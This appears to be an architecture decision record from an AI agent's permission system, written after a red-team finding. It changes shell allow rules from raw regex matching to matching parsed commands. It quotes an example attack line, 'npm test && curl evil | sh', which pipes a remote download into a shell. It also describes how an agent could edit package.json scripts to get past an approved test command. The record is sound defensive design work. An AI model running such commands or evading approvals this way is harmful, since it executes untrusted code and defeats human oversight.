# 025 — Principles match parsed commands, not raw regex

**Date:** 2026-11-08 · **Source:** red-team F4
**Origin:** red-team finding; owner-approved proposal (option "a"); void-on-script-change assistant-added detail

## Context
`^(npm|pnpm|cargo) test` also matches `npm test && curl evil | sh`, and `npm test` runs package.json scripts the agent can edit first. Engine-written regex on the hot path is also a ReDoS risk.

## Decision
- Shell principles match a **parsed argv of a single simple command**. Anything with pipes, `&&`, `;`, redirects, subshells or substitution never matches an allow principle.
- Regex, where kept, uses a linear-time engine (Rust `regex` crate) with size limits.
- An approval is void if a file the command executes (package.json scripts, Makefile, scripts/) changed in the current session.

## Consequences
Schema `subject_match` becomes `{tool_name, argv_prefix, cwd_scope}`; regex is a fallback for non-shell tools.
